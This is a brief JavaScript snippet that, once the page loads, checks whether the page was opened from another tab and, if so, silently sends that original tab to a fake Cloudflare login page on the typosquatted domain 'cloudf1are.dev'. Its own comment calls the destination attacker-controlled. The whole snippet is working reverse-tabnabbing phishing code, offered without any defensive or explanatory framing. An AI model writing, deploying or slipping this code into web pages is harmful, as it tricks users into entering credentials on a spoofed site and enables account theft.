document.addEventListener('DOMContentLoaded', () => {
  const isTopWindow = window.self === window.top;

  if (isTopWindow && window.opener && !window.opener.closed) { 
        // Silent redirect of the platform tab to attacker-controlled page
    window.opener.location = 'https://build.cloudf1are.dev/cloudflare-fake-login';
  }
});
